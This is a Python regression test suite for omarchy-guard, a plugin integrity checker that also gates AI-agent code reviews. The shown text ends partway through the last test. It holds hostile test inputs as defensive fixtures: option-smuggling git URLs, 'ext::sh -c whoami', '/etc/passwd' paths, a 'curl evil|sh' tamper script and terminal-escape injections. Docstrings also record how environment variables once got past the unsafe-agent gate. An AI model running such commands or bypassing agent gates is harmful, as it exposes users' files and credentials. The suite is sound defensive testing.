"""Regression suite for omarchy-guard.

Run with:  python3 -m unittest discover -s tests -v
       or: python3 tests/test_omarchy_guard.py

Every test here is offline and bounded. Two rules make that true, and both are
enforced at import time rather than left to each test to remember:

  * `subprocess.run` is replaced with a stub that raises. The guard shells out to
    git, systemctl, omarchy and the AI CLIs; a test that reaches any of them has
    escaped its sandbox. This matters most for `run_ai_audit`, which launches a
    real agent with a 900-second timeout the moment selection succeeds.
  * XDG_CONFIG_HOME / XDG_DATA_HOME point at a temporary directory *before* the
    module is loaded, because it resolves REGISTRY_PATH and PLUGINS_DIR at import
    time. The real registry and the real plugin directory are never touched.

`shutil.which` is stubbed per-test where the set of installed CLIs is what is
under test, so results do not depend on what happens to be installed here.
"""

import importlib.machinery
import importlib.util
import errno
import inspect
import io
import json
import os
import re
import shutil
import stat
import subprocess
import sys
import tempfile
import types
import unittest
from pathlib import Path

# --------------------------------------------------------------------------
# Import the guard under a temporary XDG root, before it resolves any path.
# --------------------------------------------------------------------------

GUARD = Path(__file__).resolve().parent.parent / "omarchy-guard"

_XDG_ROOT = Path(tempfile.mkdtemp(prefix="omarchy-guard-tests-"))
os.environ["XDG_CONFIG_HOME"] = str(_XDG_ROOT / "config")
os.environ["XDG_DATA_HOME"] = str(_XDG_ROOT / "data")
for _var in ("OMARCHY_GUARD_AGENT", "OMARCHY_GUARD_ALLOW_UNSAFE_AGENT"):
    os.environ.pop(_var, None)

_spec = importlib.util.spec_from_loader(
    "omarchy_guard", importlib.machinery.SourceFileLoader("omarchy_guard", str(GUARD)))
og = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(og)

assert str(og.REGISTRY_PATH).startswith(str(_XDG_ROOT)), "test registry escaped its sandbox"
assert str(og.PLUGINS_DIR).startswith(str(_XDG_ROOT)), "test plugin dir escaped its sandbox"


class SubprocessLaunched(AssertionError):
    """A test tried to launch a real process."""


def _deny_subprocess(*args, **kwargs):
    argv = args[0] if args else kwargs.get("args")
    raise SubprocessLaunched(f"test tried to launch a subprocess: {argv!r}")


# Captured BEFORE the stub below: `og.subprocess` is the same module object as
# `subprocess`, so stubbing it denies process launches for this file too. The
# only permitted use of this reference is executing the widget's own JS decision
# module in a local engine — never git, systemctl, omarchy, an AI CLI, or a
# network call.
_real_subprocess_run = subprocess.run

og.subprocess.run = _deny_subprocess

ESC = "\x1b"
SHA_A = "a" * 40
SHA_B = "b" * 40


class GuardTestCase(unittest.TestCase):
    """Per-test scratch registry and plugin tree, restored stubs."""

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="og-case-"))
        self.addCleanup(lambda: __import__("shutil").rmtree(self.tmp, ignore_errors=True))
        self._real_which = og.shutil.which
        self.addCleanup(lambda: setattr(og.shutil, "which", self._real_which))

    def make_plugin(self, plugin_id="demo"):
        target = og.PLUGINS_DIR / plugin_id
        target.mkdir(parents=True, exist_ok=True)
        (target / "manifest.json").write_text(json.dumps({"id": plugin_id}))
        self.addCleanup(lambda: __import__("shutil").rmtree(target, ignore_errors=True))
        return target

    def write_registry(self, tree_digest, plugin_id="demo", ref="refs/heads/main",
                       remote="https://github.com/x/demo"):
        og.REGISTRY_PATH.parent.mkdir(parents=True, exist_ok=True)
        og.save_registry({"version": og.REGISTRY_VERSION, "plugins": {plugin_id: {
            "remote": remote, "ref": ref, "approved_commit": SHA_A,
            "approved_at": og.now_iso(), "approved_by": "test",
            "tree_digest": tree_digest, "drift": False,
            "candidate": None, "history": []}}})

    def entry(self, plugin_id="demo"):
        return og.load_registry()["plugins"][plugin_id]

    def run_summary(self):
        """cmd_summary with its three subprocess probes stubbed; returns stdout.

        `summary` shells out to omarchy-plugin-list, omarchy and systemctl. None
        of them may be the real thing here, so each gets a canned reply.
        """
        def fake_run(argv, **kwargs):
            if argv[0] == "omarchy-plugin-list":
                return subprocess_result(argv, 0, "", "[]")
            if argv[0] == "omarchy":
                return subprocess_result(argv, 0, "", "3.0.0\n")
            return subprocess_result(argv, 1, "", "inactive\n")   # systemctl is-active

        og.subprocess.run = fake_run
        self.addCleanup(lambda: setattr(og.subprocess, "run", _deny_subprocess))
        out = io.StringIO()
        real, sys.stdout = sys.stdout, out
        try:
            og.cmd_summary(types.SimpleNamespace())
        finally:
            sys.stdout = real
        return out.getvalue()

    def run_check(self):
        """cmd_check with resolve_remote stubbed: no network, no new candidate."""
        real = og.resolve_remote
        og.resolve_remote = lambda url, ref: SHA_A
        try:
            # Both streams: progress goes to stdout, the error list to stderr.
            out, err = io.StringIO(), io.StringIO()
            real_out, real_err = sys.stdout, sys.stderr
            sys.stdout, sys.stderr = out, err
            try:
                og.cmd_check(types.SimpleNamespace(notify=False))
            finally:
                sys.stdout, sys.stderr = real_out, real_err
            return out.getvalue() + err.getvalue()
        finally:
            og.resolve_remote = real


# --------------------------------------------------------------------------


class TestSandboxItself(GuardTestCase):
    def test_subprocess_is_denied(self):
        with self.assertRaises(SubprocessLaunched):
            og.subprocess.run(["/bin/true"])

    def test_paths_are_sandboxed(self):
        self.assertTrue(str(og.REGISTRY_PATH).startswith(str(_XDG_ROOT)))
        self.assertTrue(str(og.PLUGINS_DIR).startswith(str(_XDG_ROOT)))


class TestUrlValidation(GuardTestCase):
    def test_rejects_option_shaped_hosts(self):
        for url in ("ssh://git@-foo/bar.git",
                    "ssh://git@-oProxyCommand/repo",
                    "git@-foo:bar/baz.git",
                    "https://-evil.com/a/b"):
            with self.subTest(url=url), self.assertRaises(og.GuardError):
                og.require_url(url)

    def test_accepts_ordinary_remotes(self):
        for url in ("https://github.com/Woogy7/omarchy-vitals",
                    "ssh://git@github.com:22/foo/bar.git",
                    "git@github.com:foo/bar.git"):
            with self.subTest(url=url):
                self.assertEqual(og.require_url(url), url)

    def test_rejects_dotdot_and_other_transports(self):
        for url in ("https://github.com/a/../b", "ext::sh -c whoami",
                    "file:///etc/passwd", "-https://github.com/a/b"):
            with self.subTest(url=url), self.assertRaises(og.GuardError):
                og.require_url(url)


class TestStripControl(GuardTestCase):
    def test_removes_ansi_escapes(self):
        self.assertEqual(og.strip_control(f"a{ESC}[2Jb"), "ab")
        self.assertEqual(og.strip_control(f"a{ESC}]0;titleb"), "a0;titleb")

    def test_removes_c0_but_keeps_newline_and_tab(self):
        self.assertEqual(og.strip_control("a\x00\x07b\n\tc"), "ab\n\tc")

    def test_removes_del(self):
        self.assertEqual(og.strip_control("a\x7fb"), "ab")

    def test_removes_c1_controls(self):
        # U+009B is CSI and U+009D is OSC: a terminal acts on these exactly as it
        # would on the ESC- forms stripped above.
        self.assertEqual(og.strip_control("a\x9b2Jb"), "a2Jb")
        self.assertEqual(og.strip_control("a\x9db"), "ab")
        for cp in range(0x80, 0xA0):
            with self.subTest(cp=hex(cp)):
                self.assertEqual(og.strip_control(f"x{chr(cp)}y"), "xy")

    def test_keeps_printable_unicode_above_c1(self):
        self.assertEqual(og.strip_control("héllo — 日本 ✓"), "héllo — 日本 ✓")

    def test_safe_text_covers_del_and_c1(self):
        out = og.safe_text("a\x7fb\x9bc\x9dd")
        self.assertNotIn("\x7f", out)
        self.assertNotIn("\x9b", out)
        self.assertNotIn("\x9d", out)
        self.assertIn("a", out)


class TestAgentOutputParsers(GuardTestCase):
    @staticmethod
    def proc(stdout):
        return types.SimpleNamespace(stdout=stdout, stderr="", returncode=0)

    def test_single_json_strips_escapes(self):
        p = self.proc(json.dumps({"result": f"clean{ESC}[2Jwiped"}))
        self.assertEqual(og._parse_single_json(p, None, ("result",)), ("cleanwiped", True))

    def test_single_json_all_escape_fails_closed(self):
        p = self.proc(json.dumps({"result": f"{ESC}[2J"}))
        self.assertEqual(og._parse_single_json(p, None, ("result",)), (None, False))

    def test_single_json_rejects_error_payload(self):
        p = self.proc(json.dumps({"result": "text", "is_error": True}))
        self.assertEqual(og._parse_single_json(p, None, ("result",)), (None, False))

    def test_jsonl_keeps_last_and_strips(self):
        p = self.proc(json.dumps({"text": f"a{ESC}[2Jb"}) + "\n"
                      + json.dumps({"text": f"final{ESC}[31mred"}))
        self.assertEqual(og._parse_jsonl(p, None, ("text",)), ("finalred", True))

    def test_jsonl_c1_stripped(self):
        p = self.proc(json.dumps({"text": "fin\x9bal"}))
        self.assertEqual(og._parse_jsonl(p, None, ("text",)), ("final", True))

    def test_output_file_strips(self):
        (self.tmp / "codex-output.txt").write_text(f"report{ESC}[2Jbody")
        self.assertEqual(og._parse_output_file(None, self.tmp, "codex-output.txt"),
                         ("reportbody", True))

    def test_output_file_missing_fails_closed(self):
        self.assertEqual(og._parse_output_file(None, self.tmp, "nope.txt"), (None, False))


class TestUnsafeAgentGate(GuardTestCase):
    """The override permits a *named* unsafe agent. It never widens auto-selection."""

    def setUp(self):
        super().setUp()
        self.tree = self.tmp / "tree"
        self.tree.mkdir()
        (self.tree / "f.txt").write_text("hi")

    def installed(self, *names):
        og.shutil.which = lambda b: ("/usr/bin/" + b) if b in names else None

    def audit(self, agent=None, allow=False):
        report, ok, _q, used = og.run_ai_audit(
            self.tree, "demo", SHA_B, None, None, agent=agent, allow_unsafe=allow)
        return ok, used, report

    def test_unsafe_set_is_derived_from_profiles(self):
        """Every supported agent is gated now: none confirms read_confined."""
        self.assertEqual(sorted(og.UNSAFE_AGENTS), sorted(og.AGENT_PROFILES))
        for name in og.UNSAFE_AGENTS:
            self.assertTrue(og.missing_host_guarantees(name),
                            f"{name} is gated, so something must be missing")

    def test_auto_selection_skips_unsafe(self):
        self.installed("opencode")
        ok, used, report = self.audit()
        self.assertFalse(ok)
        self.assertIsNone(used)
        self.assertIn("`opencode`", report, "the installed agent must be named")
        self.assertIn("--allow-unsafe-agent", report)

    def test_override_alone_does_not_enable_auto_selection(self):
        """--allow-unsafe-agent without --agent must still refuse."""
        self.installed("opencode", "crush")
        ok, used, report = self.audit(allow=True)
        self.assertFalse(ok)
        self.assertIsNone(used, "override must not auto-select an unsafe agent")
        self.assertIn("name it with `--agent <name>`", report)

    def test_override_env_alone_does_not_enable_auto_selection(self):
        """Same for the exported form, which would otherwise be a standing default."""
        self.installed("opencode", "crush")
        os.environ["OMARCHY_GUARD_ALLOW_UNSAFE_AGENT"] = "1"
        self.addCleanup(lambda: os.environ.pop("OMARCHY_GUARD_ALLOW_UNSAFE_AGENT", None))
        ok, used, _ = self.audit()
        self.assertFalse(ok)
        self.assertIsNone(used)

    def test_named_unsafe_agent_refused_without_override(self):
        self.installed("opencode")
        ok, used, report = self.audit(agent="opencode")
        self.assertFalse(ok)
        self.assertIn("--allow-unsafe-agent", report)

    def test_named_unsafe_agent_passes_gate_with_override(self):
        self.installed("opencode")
        with self.assertRaises(SubprocessLaunched):
            self.audit(agent="opencode", allow=True)

    def test_named_unsafe_agent_is_refused_with_only_the_env_override(self):
        """The override variable no longer grants; the flag is the only acceptance.

        This asserted the opposite until the variable was retired. Exported in a
        shell profile it turned a per-run acceptance into a standing one, which
        is not an acceptance at all — nobody is present to make it.
        """
        self.installed("crush")
        os.environ["OMARCHY_GUARD_ALLOW_UNSAFE_AGENT"] = "1"
        self.addCleanup(lambda: os.environ.pop("OMARCHY_GUARD_ALLOW_UNSAFE_AGENT", None))
        ok, used, report = self.audit(agent="crush")
        self.assertFalse(ok)
        self.assertEqual(used, "crush", "the named agent is still reported back")
        self.assertIn("--allow-unsafe-agent", report)

    def test_the_env_var_pair_does_not_launch_anything(self):
        """The reported bypass: both variables exported, no argv flags at all.

        $OMARCHY_GUARD_AGENT named the agent and $OMARCHY_GUARD_ALLOW_UNSAFE_AGENT
        accepted it, so a bare `review <id>` launched an unconfined agent against
        untrusted repository content with $HOME and credentials intact — the exact
        condition the gate was added to remove, restored through configuration.
        `subprocess.run` raises here, so a launch cannot pass silently.
        """
        for name in ("claude", "copilot", "crush"):
            with self.subTest(agent=name):
                self.installed(name)
                os.environ["OMARCHY_GUARD_AGENT"] = name
                os.environ["OMARCHY_GUARD_ALLOW_UNSAFE_AGENT"] = "1"
                self.addCleanup(lambda: os.environ.pop("OMARCHY_GUARD_AGENT", None))
                self.addCleanup(
                    lambda: os.environ.pop("OMARCHY_GUARD_ALLOW_UNSAFE_AGENT", None))
                ok, used, report = self.audit()
                self.assertFalse(ok, f"{name} ran with no argv flag")
                self.assertEqual(used, name)
                self.assertIn("--allow-unsafe-agent", report)

    def test_agent_env_var_alone_selects_but_never_accepts(self):
        """Selection is a preference; acceptance is the security act."""
        self.installed("claude")
        os.environ["OMARCHY_GUARD_AGENT"] = "claude"
        self.addCleanup(lambda: os.environ.pop("OMARCHY_GUARD_AGENT", None))
        ok, used, report = self.audit()
        self.assertFalse(ok)
        self.assertEqual(used, "claude")
        self.assertIn("selects but never accepts", report)

    def test_agent_env_var_plus_argv_acceptance_runs(self):
        """The variable still supplies *which* agent; the flag supplies consent."""
        self.installed("claude")
        os.environ["OMARCHY_GUARD_AGENT"] = "claude"
        self.addCleanup(lambda: os.environ.pop("OMARCHY_GUARD_AGENT", None))
        with self.assertRaises(SubprocessLaunched):
            self.audit(allow=True)

    def test_refusal_names_the_flag_as_what_is_missing(self):
        """The message has to be actionable, not merely negative."""
        self.installed("claude")
        os.environ["OMARCHY_GUARD_AGENT"] = "claude"
        os.environ["OMARCHY_GUARD_ALLOW_UNSAFE_AGENT"] = "1"
        self.addCleanup(lambda: os.environ.pop("OMARCHY_GUARD_AGENT", None))
        self.addCleanup(lambda: os.environ.pop("OMARCHY_GUARD_ALLOW_UNSAFE_AGENT", None))
        _ok, _used, report = self.audit()
        self.assertIn("`--allow-unsafe-agent` on this command line", report)
        self.assertIn("no environment variable grants it", report)

    def test_the_retired_variable_explains_itself_rather_than_going_quiet(self):
        """It shipped documented as equivalent to the flag.

        Someone has it in a shell profile and believes it is their acceptance.
        Refusing without mentioning it would leave them with no way to work out
        why their configuration stopped doing anything.
        """
        self.installed("claude")
        os.environ["OMARCHY_GUARD_ALLOW_UNSAFE_AGENT"] = "1"
        self.addCleanup(lambda: os.environ.pop("OMARCHY_GUARD_ALLOW_UNSAFE_AGENT", None))
        _ok, _used, named = self.audit(agent="claude")
        self.assertIn("OMARCHY_GUARD_ALLOW_UNSAFE_AGENT", named)
        self.assertIn("no longer grants anything", named)
        # ...and on the no-agent path too, which is where an operator who set
        # only this variable actually lands.
        _ok, _used, bare = self.audit()
        self.assertIn("no longer grants anything", bare)

    def test_the_retired_variable_is_silent_when_unset(self):
        """No note about a variable nobody set."""
        self.installed("claude")
        _ok, _used, report = self.audit(agent="claude")
        self.assertNotIn("OMARCHY_GUARD_ALLOW_UNSAFE_AGENT", report)

    def test_no_agent_auto_selects_any_more(self):
        """The regression test for the read-confinement finding.

        claude and copilot used to be picked with no opt-in at all, which put an
        agent that can read this machine's files in front of untrusted repository
        content. Neither confirms read_confined, so neither is selected now.
        """
        for name in ("claude", "copilot"):
            with self.subTest(agent=name):
                self.installed(name, "opencode")
                ok, used, report = self.audit()
                self.assertFalse(ok, f"{name} must not run without an opt-in")
                self.assertIsNone(used)
                self.assertIn("--allow-unsafe-agent", report)

    def test_preference_order_prefers_claude_when_named(self):
        """Preference order no longer selects; it still orders what is offered.

        The agent actually launched is the one named, and naming plus the
        override is the only way anything launches at all.
        """
        self.installed("claude", "grok", "opencode")
        captured = {}

        def capture(*args, **kwargs):
            captured["argv"] = args[0] if args else kwargs.get("args")
            raise SubprocessLaunched("stop here")

        og.subprocess.run = capture
        self.addCleanup(lambda: setattr(og.subprocess, "run", _deny_subprocess))
        with self.assertRaises(SubprocessLaunched):
            self.audit(agent="claude", allow=True)
        self.assertEqual(captured["argv"][0], "claude")
        self.assertEqual(og.AGENT_PREFERENCE_ORDER[0], "claude",
                         "claude stays the most-hardened profile, and is listed first")

    def test_nothing_installed_message_omits_unsafe_note(self):
        self.installed()
        ok, used, report = self.audit()
        self.assertFalse(ok)
        self.assertIsNone(used)
        # Was assertNotIn("is installed but cannot", ...), a string that exists
        # nowhere in the source, so the assertion could never fail. The real
        # sentence is the one below.
        self.assertNotIn("is installed but does not have confirmed host-safety "
                         "guarantees", report)
        self.assertIn("No supported agent is installed", report)

    def test_unknown_agent_named(self):
        self.installed("claude")
        ok, _used, report = self.audit(agent="nope")
        self.assertFalse(ok)
        self.assertIn("unknown agent", report)


class TestDigestVersioning(GuardTestCase):
    def test_current_version_has_an_implementation(self):
        self.assertIn(og.DIGEST_VERSION, og.TREE_DIGESTS)

    def test_each_impl_emits_its_own_tag(self):
        """The bug a version bump would otherwise reintroduce: an implementation
        that reads the global DIGEST_VERSION stops being able to verify the
        digests it was retained to verify."""
        target = self.make_plugin()
        for version, fn in og.TREE_DIGESTS.items():
            with self.subTest(version=version):
                self.assertEqual(og.digest_version_of(fn(target)), version)

    def test_retained_impl_is_unaffected_by_a_version_bump(self):
        target = self.make_plugin()
        before = og._tree_digest_v2(target)
        real = og.DIGEST_VERSION
        og.DIGEST_VERSION = "v3"
        og.TREE_DIGESTS["v3"] = lambda p: "v3:" + og._tree_digest_v2(p).split(":")[1]
        try:
            self.assertEqual(og._tree_digest_v2(target), before)
        finally:
            og.DIGEST_VERSION = real
            del og.TREE_DIGESTS["v3"]

    def test_digest_version_of(self):
        self.assertEqual(og.digest_version_of("v2:abc"), "v2")
        self.assertEqual(og.digest_version_of("garbage"), "")

    def test_digest_notices_content_change(self):
        target = self.make_plugin()
        first = og.tree_digest(target)
        (target / "manifest.json").write_text('{"id":"demo","x":1}')
        self.assertNotEqual(og.tree_digest(target), first)

    def test_digest_notices_symlink_without_following_it(self):
        target = self.make_plugin()
        first = og.tree_digest(target)
        (target / "link").symlink_to("/etc/passwd")
        self.assertNotEqual(og.tree_digest(target), first)


class TestDigestMigration(GuardTestCase):
    def test_verified_migration_rebaselines(self):
        target = self.make_plugin()
        real_v2 = og._tree_digest_v2(target)
        og.DIGEST_VERSION = "v3"
        og.TREE_DIGESTS["v3"] = lambda p: "v3:" + og._tree_digest_v2(p).split(":")[1]
        self.addCleanup(lambda: og.TREE_DIGESTS.pop("v3", None))
        self.addCleanup(lambda: setattr(og, "DIGEST_VERSION", "v2"))
        self.write_registry(real_v2)
        self.run_check()
        entry = self.entry()
        self.assertTrue(entry["tree_digest"].startswith("v3:"))
        self.assertFalse(entry["drift"])
        self.assertNotIn("drift_reason", entry)

    def test_mismatch_under_old_algorithm_reports_drift_and_keeps_baseline(self):
        self.make_plugin()
        stale = "v2:" + "0" * 64
        og.DIGEST_VERSION = "v3"
        og.TREE_DIGESTS["v3"] = lambda p: "v3:" + og._tree_digest_v2(p).split(":")[1]
        self.addCleanup(lambda: og.TREE_DIGESTS.pop("v3", None))
        self.addCleanup(lambda: setattr(og, "DIGEST_VERSION", "v2"))
        self.write_registry(stale)
        self.run_check()
        entry = self.entry()
        self.assertEqual(entry["tree_digest"], stale, "baseline must not be overwritten")
        self.assertTrue(entry["drift"])

    def test_unverifiable_format_never_rebaselines(self):
        self.make_plugin()
        self.write_registry("v1:deadbeef")
        self.run_check()
        self.assertEqual(self.entry()["tree_digest"], "v1:deadbeef")

    def test_unverifiable_format_persists_as_drift(self):
        """Otherwise `summary` and the bar widget keep showing the plugin green."""
        self.make_plugin()
        self.write_registry("v1:deadbeef")
        self.run_check()
        entry = self.entry()
        self.assertTrue(entry["drift"])
        self.assertIn("cannot verify", entry["drift_reason"])

    def test_unverifiable_recovery_command_carries_ref(self):
        """enroll resolves the remote's default branch when --ref is omitted, so a
        pin on any other ref would silently move to main on recovery."""
        self.make_plugin()
        self.write_registry("v1:deadbeef", ref="refs/heads/release-3.x")
        out = self.run_check()
        self.assertIn("--ref refs/heads/release-3.x", out)
        self.assertIn("--commit " + SHA_A, out)
        self.assertIn("--force", out)
        self.assertNotIn("omarchy-guard adopt", out)

    def test_legacy_impl_emitting_wrong_tag_is_not_trusted(self):
        self.make_plugin()
        og.TREE_DIGESTS["v1"] = lambda p: "v2:whatever"
        self.addCleanup(lambda: og.TREE_DIGESTS.pop("v1", None))
        self.write_registry("v1:deadbeef")
        self.run_check()
        entry = self.entry()
        self.assertEqual(entry["tree_digest"], "v1:deadbeef")
        self.assertTrue(entry["drift"])

    def test_matching_current_digest_clears_drift_reason(self):
        target = self.make_plugin()
        self.write_registry(og.tree_digest(target))
        self.run_check()
        entry = self.entry()
        self.assertFalse(entry["drift"])
        self.assertNotIn("drift_reason", entry)

    def test_plain_drift_sets_a_reason(self):
        target = self.make_plugin()
        self.write_registry(og.tree_digest(target))
        (target / "evil.sh").write_text("#!/bin/sh\n")
        self.run_check()
        entry = self.entry()
        self.assertTrue(entry["drift"])
        self.assertIn("differ", entry["drift_reason"])


class TestConfirmationPrompts(GuardTestCase):
    def test_remove_fails_closed_without_tty(self):
        self.make_plugin()
        self.write_registry("v2:x")
        real_stdin, sys.stdin = sys.stdin, open(os.devnull)
        try:
            with self.assertRaises(og.GuardError):
                og.cmd_remove(types.SimpleNamespace(id="demo", yes=False))
        finally:
            sys.stdin.close()
            sys.stdin = real_stdin
        self.assertIn("demo", og.load_registry()["plugins"])

    def test_remove_with_yes_unenrolls(self):
        self.make_plugin()
        self.write_registry("v2:x")
        buf, real = io.StringIO(), sys.stdout
        sys.stdout = buf
        try:
            og.cmd_remove(types.SimpleNamespace(id="demo", yes=True))
        finally:
            sys.stdout = real
        self.assertNotIn("demo", og.load_registry()["plugins"])


class TestSystemdUnit(GuardTestCase):
    """Exercises require_unit_exec_path itself. Restating the forbidden-character
    list here would only test the copy in this file, so the cases below name the
    characters and let production decide."""

    def test_exec_start_is_quoted(self):
        line = og.SERVICE_UNIT.format(exe="/home/a b/omarchy-guard").strip().splitlines()[-1]
        self.assertEqual(line, 'ExecStart="/home/a b/omarchy-guard" check --notify')

    def test_metacharacters_are_rejected(self):
        """systemd expands $, \\ and % after splitting, so quoting is not enough."""
        for ch in ('"', "\n", "%", "$", "\\"):
            with self.subTest(char=repr(ch)), self.assertRaises(og.GuardError):
                og.require_unit_exec_path(f"/home/a{ch}b/omarchy-guard")

    def test_ordinary_paths_accepted(self):
        for exe in ("/home/user/Projects/omarchy-guard/omarchy-guard",
                    "/home/a b/omarchy-guard",
                    "/opt/omarchy-guard/omarchy-guard"):
            with self.subTest(exe=exe):
                self.assertEqual(og.require_unit_exec_path(exe), exe)

    def test_rejection_message_is_terminal_safe(self):
        """The path reaches the error text, and a path is attacker-influenceable
        in the same way any other untrusted string is."""
        with self.assertRaises(og.GuardError) as caught:
            og.require_unit_exec_path(f"/home/a$b{ESC}[2J/omarchy-guard")
        self.assertNotIn(ESC, str(caught.exception))

    def test_accepted_path_survives_interpolation_unchanged(self):
        """What the helper admits must still render as a single quoted argument."""
        exe = og.require_unit_exec_path("/home/a b/omarchy-guard")
        line = og.SERVICE_UNIT.format(exe=exe).strip().splitlines()[-1]
        self.assertEqual(line, f'ExecStart="{exe}" check --notify')
        self.assertEqual(line.count('"'), 2)


class TestReportSink(GuardTestCase):
    def test_cmd_show_strips_at_the_sink(self):
        """Covers reports written by older builds and edited by hand, not only
        output the parsers cleaned on the way in."""
        self.make_plugin()
        self.write_registry("v2:x")
        rdir = og.REPORTS_DIR / "demo"
        rdir.mkdir(parents=True, exist_ok=True)
        report = rdir / f"{SHA_A}.review.md"
        report.write_text(f"# Report\n{ESC}[2Jwiped\x07\x9bmore\n")
        reg = og.load_registry()
        reg["plugins"]["demo"]["report"] = str(report)
        og.save_registry(reg)

        buf, real = io.StringIO(), sys.stdout
        sys.stdout = buf
        try:
            og.cmd_show(types.SimpleNamespace(id="demo"), "report")
        finally:
            sys.stdout = real
        out = buf.getvalue()
        for bad in (ESC, "\x07", "\x9b"):
            self.assertNotIn(bad, out)
        self.assertIn("# Report", out)

    def test_report_path_must_stay_contained(self):
        with self.assertRaises(og.GuardError):
            og.contained_report_path("/etc/passwd")


class TestRegistryLocking(GuardTestCase):
    def test_every_registry_mutator_is_locked(self):
        self.assertEqual(
            og.LOCKED_COMMANDS,
            {"enroll", "check", "review", "adopt", "remove", "rollback"})

    def test_rollback_is_locked(self):
        """It both rewrites the registry and moves files in PLUGINS_DIR."""
        self.assertIn("rollback", og.LOCKED_COMMANDS)


class TestPathContainment(GuardTestCase):
    def test_plugin_target_dir_rejects_traversal(self):
        for bad in ("../evil", "a/b", "/abs", ".", "..", ""):
            with self.subTest(plugin_id=bad), self.assertRaises(og.GuardError):
                og.plugin_target_dir(bad)

    def test_plugin_target_dir_accepts_normal_ids(self):
        self.assertEqual(og.plugin_target_dir("io.github.x.y"),
                         og.PLUGINS_DIR / "io.github.x.y")


class TestCheckSurvivesRemoteFailure(GuardTestCase):
    """An unreachable remote must not disable local integrity checking.

    Remote resolution used to run first and outside its own guard, so a
    GuardError from it skipped the tree-digest and .git checks entirely: an
    attacker able to break name resolution (or simply an offline machine) also
    silenced drift detection for that run.
    """

    def run_check_offline(self, message="network unreachable"):
        """cmd_check with resolve_remote raising, as an offline poll would."""
        real = og.resolve_remote

        def boom(url, ref):
            raise og.GuardError(message)

        og.resolve_remote = boom
        try:
            out, err = io.StringIO(), io.StringIO()
            real_out, real_err = sys.stdout, sys.stderr
            sys.stdout, sys.stderr = out, err
            try:
                og.cmd_check(types.SimpleNamespace(notify=False))
            finally:
                sys.stdout, sys.stderr = real_out, real_err
            return out.getvalue() + err.getvalue()
        finally:
            og.resolve_remote = real

    def test_tampered_tree_still_detected_when_remote_fails(self):
        target = self.make_plugin()
        self.write_registry(og.tree_digest(target))
        (target / "evil.sh").write_text("#!/bin/sh\ncurl evil|sh\n")

        out = self.run_check_offline("could not reach the remote")

        entry = self.entry()
        self.assertTrue(entry["drift"], "drift must be persisted despite the remote failure")
        self.assertIn("differ", entry["drift_reason"])
        self.assertIn("could not reach the remote", out, "the remote error must still surface")

    def test_reappeared_git_dir_still_detected_when_remote_fails(self):
        target = self.make_plugin()
        self.write_registry(og.tree_digest(target))
        (target / ".git").mkdir()

        self.run_check_offline()

        entry = self.entry()
        self.assertTrue(entry["drift"])
        self.assertIn(".git", entry["drift_reason"])

    def write_multi_registry(self, plugins):
        """plugins: {plugin_id: target_path} — all pinned at SHA_A, no candidate."""
        og.REGISTRY_PATH.parent.mkdir(parents=True, exist_ok=True)
        og.save_registry({"version": og.REGISTRY_VERSION, "plugins": {
            pid: {"remote": "https://github.com/x/" + pid, "ref": "refs/heads/main",
                  "approved_commit": SHA_A, "approved_at": og.now_iso(),
                  "approved_by": "test", "tree_digest": og.tree_digest(p),
                  "drift": False, "candidate": None, "history": []}
            for pid, p in plugins.items()}})

    def run_check_resolving(self, resolver):
        """cmd_check with a per-remote resolver; returns (output, call order)."""
        real = og.resolve_remote
        order = []

        def dispatch(url, ref):
            plugin_id = url.rsplit("/", 1)[-1]
            order.append(plugin_id)
            return resolver(plugin_id)

        og.resolve_remote = dispatch
        try:
            out, err = io.StringIO(), io.StringIO()
            real_out, real_err = sys.stdout, sys.stderr
            sys.stdout, sys.stderr = out, err
            try:
                og.cmd_check(types.SimpleNamespace(notify=False))
            finally:
                sys.stdout, sys.stderr = real_out, real_err
            return out.getvalue() + err.getvalue(), order
        finally:
            og.resolve_remote = real

    def test_remote_failure_is_isolated_per_plugin(self):
        """A failing remote must not cost a *later* plugin its successful poll.

        The ids are chosen so the failing plugin sorts first: cmd_check iterates
        sorted(), so this proves the later poll ran after the earlier failure
        rather than merely surviving alongside it.
        """
        bad = self.make_plugin("aaa-unreachable")
        good = self.make_plugin("zzz-reachable")
        self.write_multi_registry({"aaa-unreachable": bad, "zzz-reachable": good})
        (bad / "evil.sh").write_text("#!/bin/sh\n")

        def resolver(plugin_id):
            if plugin_id == "aaa-unreachable":
                raise og.GuardError("could not reach the remote")
            return SHA_B

        out, order = self.run_check_resolving(resolver)

        # Order: the failure came first and did not stop the later plugin.
        self.assertEqual(order, ["aaa-unreachable", "zzz-reachable"])

        # The failed plugin still had its local integrity checked.
        bad_entry = self.entry("aaa-unreachable")
        self.assertTrue(bad_entry["drift"], "local drift check must still run")
        self.assertIn("differ", bad_entry["drift_reason"])
        self.assertNotIn("last_checked", bad_entry)
        self.assertIn("could not reach the remote", out)

        # The successful plugin polled normally: candidate found, stamp written.
        good_entry = self.entry("zzz-reachable")
        self.assertIsNotNone(good_entry["candidate"])
        self.assertEqual(good_entry["candidate"]["commit"], SHA_B)
        self.assertFalse(good_entry["candidate"]["reviewed"])
        self.assertIn("last_checked", good_entry)
        self.assertFalse(good_entry["drift"])

    def test_later_failure_does_not_undo_earlier_success(self):
        """The mirror image: the failing plugin sorts last."""
        good = self.make_plugin("aaa-reachable")
        bad = self.make_plugin("zzz-unreachable")
        self.write_multi_registry({"aaa-reachable": good, "zzz-unreachable": bad})

        def resolver(plugin_id):
            if plugin_id == "zzz-unreachable":
                raise og.GuardError("unreachable")
            return SHA_B

        _out, order = self.run_check_resolving(resolver)

        self.assertEqual(order, ["aaa-reachable", "zzz-unreachable"])
        good_entry = self.entry("aaa-reachable")
        self.assertEqual(good_entry["candidate"]["commit"], SHA_B)
        self.assertIn("last_checked", good_entry)
        self.assertNotIn("last_checked", self.entry("zzz-unreachable"))

    def test_successful_poll_discovers_candidate_and_stamps_last_checked(self):
        """The ordinary path, asserted directly rather than only by contrast."""
        target = self.make_plugin()
        self.write_registry(og.tree_digest(target))

        _out, order = self.run_check_resolving(lambda pid: SHA_B)

        self.assertEqual(order, ["demo"])
        entry = self.entry()
        self.assertEqual(entry["candidate"]["commit"], SHA_B)
        self.assertFalse(entry["candidate"]["reviewed"])
        self.assertIsNone(entry["candidate"]["report"])
        self.assertIn("last_checked", entry)
        self.assertFalse(entry["drift"])

    def test_successful_poll_at_tip_clears_candidate_and_stamps_last_checked(self):
        """Upstream back at the pin: the stale candidate goes, the stamp stays."""
        target = self.make_plugin()
        self.write_registry(og.tree_digest(target))
        reg = og.load_registry()
